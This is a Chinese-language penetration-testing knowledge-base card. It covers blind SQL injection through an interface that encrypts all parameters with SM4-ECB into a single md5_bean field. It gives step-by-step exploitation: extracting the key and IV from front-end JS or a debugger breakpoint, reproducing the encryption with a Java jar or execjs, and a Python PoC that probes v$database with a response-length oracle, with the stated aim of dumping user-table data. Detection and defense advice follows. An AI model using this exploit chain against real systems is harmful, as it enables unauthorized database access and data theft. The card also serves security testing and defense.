---
id: web-generic-sqli-sm4-ecb-all-params-encrypted-blind
title: 前端 SM4-ECB 全参数统一加密下的 SQL 盲注：从 base.js/运行时断点取 secretkey/iv，用 Java jar 或 execjs 复刻加密后按响应长度盲注
type: scenario
domain: web
path: web/generic/sqli
technique: sm4-ecb-all-params-encrypted-blind-sqli
tags:
- sqli
- blind
- sm4
- ecb
- frontend-encryption
- execjs
- java
- obfuscation
- oracle
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V993
  verified_at: '2026-11-21T18:23:43+08:00'
  notes: 已对照原文与全部14张图核对：图01 明文 _WHERE_ SQL、图02 v$database 长度盲注(真3311/假1795)、图03 md5_bean 密文请求、图04 base64.js SM4Util secretKey/iv 与 encryptData_ECB、图05 Java SM4Utils 加解密、图06 SY_ORG_USER 用户数据盲注、图07 owner 表数量、图08-12 DevTools 定位 md5_bean 构造与混淆 JS 运行时读出 secretKey/iv、图13 Java 解密、图14 execjs 调站点 JS 加密对比，均与卡内一致。原文 Oracle 盲注，阈值按原文脚本 >3000（早期截图用2000亦一致）。dedup 仅自身 duplicate=1，最近候选为 AES-CBC 单参数 sqlmap tamper 卡与前端加密逆向卡，非同链；dup-scan 无 pair。核对中将叙述性“作者”改为“原文”以符合卡内不含作者要求，已同步 staging。未验证点：未复现；密钥/域名原文打码。
url: /docs/web/generic/sqli/web-generic-sqli-sm4-ecb-all-params-encrypted-blind/
draft: false
kb_aliases:
- SM4 加密参数注入
- md5_bean SM4 盲注
- encryptData_ECB
- 全参数统一加密 sqlmap 失效
- execjs 调 SM4 加密
- 前端 JS 混淆后取 key/iv
- v$database 盲注
---

## 一句话结论

接口把整组参数统一 JSON 化后用 SM4-ECB 加密成单个 `md5_bean` 字段提交时，sqlmap 的单值 tamper 不再适用；但加密 key/iv 就在前端 `base.js` 的 `encryptData_ECB` 里（JS 混淆后也可在浏览器断点中读到运行时值），攻击者用 Java 的 SM4 实现（原文打包 `sm4Decode.jar`）或 execjs 调用站点加密函数复刻加密，把带 SQL payload 的 `_searchWhere` 放进明文 JSON 后整体加密发送，再按响应长度（>3000 为真）做布尔盲注，即可在“加密修复”后继续拖库（原文注入 Oracle 并取出用户表数据）。

## 原理

- **前端加密不是安全边界**：浏览器必须能完成加密，因此 key/iv、算法、模式与序列化方式必然存在于 JS 或运行时内存中。即使 JS 被压缩/混淆，代码仍要正常执行，下断点后调试窗口可直接看到 `secretkey`、`iv` 等运行时变量。
- **加密粒度决定 sqlmap 是否可用**：本例把整个参数对象（`_searchWhere`、`title`、`paramsFlag`、`parWhere` 等）JSON 序列化后统一加密为一个 `md5_bean` 参数。sqlmap 的 tamper 只处理“注入点的值”，无法处理“整包加密”，所以必须自己写脚本：构造明文 JSON → 整体加密 → POST `md5_bean=密文`。
- **实现必须与后端一致**：原文 Python 的 SM4 实现结果与后端不一致，因为后端是 Java 解密；改用 Java SM4 实现（打包成 jar 由 Python 调用）后成功。后续发现也可以直接把站点自己的加密 JS 扣出来，用 execjs/Node 调用其 `encryptData_ECB` 方法（注意 JS 中需先 `new` 一个对象再调用方法），省去跨语言实现差异。
- **加密算法细节**：`base.js` 的 `encryptData_ECB` 明确使用 SM4，包含 `secretkey` 与 `iv`（ECB 模式下 IV 实际不参与，但实现常保留参数）；前端把明文加密后作为 `md5_bean` 传输，服务端解密后把 `_searchWhere` 等字段直接拼进 SQL。
- **盲注 oracle**：明文 `_searchWhere` 可放任意条件，如 `and (select length(name) from v$database)=N`；服务端按条件真/假返回不同内容，原文以响应长度判断（真时 >3000，假时较短），先爆库名长度/库名，再枚举表、列与数据。
- **JS 混淆后的密钥获取**：原文第三次测试时加密 JS 已压缩/混淆。无需解密 JS：用抓包 URL 在 Chrome DevTools 全局搜索定位 `md5_bean` 构造位置，打 XHR/事件断点，进入 `base64.js` 后单步执行，运行时即可看到 key/iv；再找一份 `base64.js` 源码按同样逻辑改写，用 Python `execjs` 调用加密，替换掉 Java jar。
- **危害证明**：客户质疑“1=1/1=2 返回不同、暴露数据库版本有什么用”，原文继续注出用户表数据、owner 表数量等，证明加密传输下的注入仍可造成数据泄露；前端加密只是让 WAF/手工测试看不到明文，不改变服务端拼接 SQL 的本质。

## 触发条件

- 存在 SQL 注入（参数被拼进 SQL），且前端对参数（尤其是整组参数）做 SM4/AES 等加密后提交。
- 加密 key/iv/函数可从 JS 直接读取，或可在浏览器断点运行时获取；JS 混淆不影响运行时值。
- 服务端解密后不复验/不参数化，直接把明文拼入 SQL；存在可观测的布尔/长度/时间差异。
- 攻击者能在本地复刻加密（Java 同实现、execjs 调站点 JS、或同算法库）。

## 利用步骤

1. 抓包观察参数：出现高熵/定长的 `md5_bean` 一类字段，其他业务字段消失，说明整包加密；先用 1=1/1=2 或 true/false 条件确认注入与响应差异（长度、内容、状态）。
2. 定位加密代码：全局搜索 `sm4`、`encryptData_ECB`、`secretkey`、`iv`、`md5_bean`；找到 `base.js` 等文件中的加密函数与密钥。
3. JS 被混淆时：在 Sources 中对构造 `md5_bean` 的代码下断点（或 XHR/fetch 断点按 URL），触发请求后单步进入加密函数，从调试窗口读取 key/iv 与参数格式。
4. 复刻加密：优先直接用 execjs/Node 调用站点加密函数（先 `new` 对象再调用方法）；若后端为 Java 且 Python 库结果不一致，使用 Java 的 SM4 实现/打包 jar 调用；用已知明文加密后与前端结果对比验证。
5. 构造明文 JSON，把 payload 放入 SQL 字段（如 `_searchWhere`：`and (select length(name) from v$database)=N`），整体加密后作为 `md5_bean` POST。
6. 布尔盲注：对条件真假比较响应长度/内容（原文真 >3000）；先爆数据库长度/名称，再枚举表名、列名与数据（原文取出用户表数据、owner 表数量）。
7. 每次复测/JS 更新后重新定位加密函数与 key/iv，更新脚本；只在授权范围与最小必要数据下验证。

## PoC

原文 Python 脚本骨架（Java jar 复刻加密 + 长度盲注，域名/密钥已脱敏）：

```python
import requests, json, os
from urllib.parse import quote

def attack(payload):
    # 明文 JSON：payload 放入 _searchWhere，其余字段按抓包补齐
    data = json.dumps({
        "_searchWhere": payload, "title": "", "paramsFlag": "false",
        "parVar": "", "frameId": "=", "readOnly": "", "extWhere": "\\",
        "type": "", "parWhere": "", "dataFlag": ""
    })
    data = quote(data, 'utf-8')
    # 调用与后端一致的 Java SM4 实现（原文 sm4Decode.jar）
    enc = "".join(os.popen("java -Dmoudle=e -Dstr=%s -jar sm4Decode.jar" % data).readlines())
    r = requests.post("http://<target>/<api>", data={"md5_bean": enc},
                      headers={"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"})
    return len(r.text)

for i in range(1, 20):
    if attack("and (select length(name) from v$database)=%d" % i) > 3000:
        print("数据库长度:", i); break
```

```javascript
// JS 混淆后：从断点拿到 key/iv 与加密函数，execjs 直接调用（示意）
const ctx = require('execjs').compile(js_code);
const enc = ctx.call('encryptData_ECB', plaintext_json);  // 或先 new 对象再调用方法
```

```text
# 真条件响应长度 > 3000，假条件明显更短；据此逐位/逐值盲注
```

说明：原文脚本用 `os.popen` 调 `sm4Decode.jar`；后续改用 execjs 调站点 `base64.js` 中的 SM4 实现，效果等价。密钥、域名与接口路径未在文中给出，均以占位符表示。

## 变体与关联

- **与 [[web-generic-sqli-aes-cbc-encrypted-param-sqlmap-custom-tamper]] 的差异**：该卡是单个 `SQL_WHERE` 参数 AES-CBC 加密，可写 sqlmap tamper 直接跑；本卡是整组参数统一 SM4-ECB 加密成单字段，sqlmap tamper 不适用，需要自写 Python/execjs/jar 脚本，且存在 Java/Python 实现差异与 JS 混淆后的运行时取 key。
- **前端加密逆向方法**：[[code-analysis-reverse-frontend-request-response-encryption-automation]]、[[code-analysis-reverse-obfuscation-jquery-ajax-rsa-aes-keyscript-automation]]、[[code-analysis-reverse-obfuscation-frontend-d1d2d3-sm4-sm2-envelope]]（SM4/SM2 信封与 execjs 复刻）。
- **变体**：key/iv 放在 JWT/localStorage/接口下发；加密后再 Base64/Hex/URL 编码；只加密部分字段时仍可尝试 sqlmap tamper；JS 混淆可换用 js2py/jsdom/Node 或直接扣函数。
- **边界**：服务端加时间戳/nonce/签名、key 每会话轮换且不可从客户端获得、无稳定布尔/长度 oracle、或服务端改用参数化查询时，本链失效；Java 与 Python 的 SM4 填充/字节序/编码差异会导致密文不被接受，需按前端输出校准。

## 检测与防御

- **开发侧**：前端加密只保护传输机密性，不能替代服务端校验；SQL 一律参数化/预编译，禁止把解密后的字段拼接进 SQL。
- **密钥管理**：不要把长期固定的 key/iv 硬编码在前端 JS；即使混淆也只是提高逆向成本，不是安全边界；敏感加密应在服务端完成。
- **网关/WAF**：在网关侧解密后做 SQL 语法与异常检测；对高熵/整包加密参数做长度、频率、响应差异关联分析。
- **检测**：同一接口短时间内大量不同密文的 `md5_bean` 请求，且响应长度呈两簇分布（布尔盲注特征）；解密日志中出现 `v$database`、`length(`、`and 1=1` 等片段；会话查询频率异常。
- **响应**：发现注入后修复参数化查询与鉴权，轮换前端使用的密钥（若可），排查是否已导出敏感表数据。
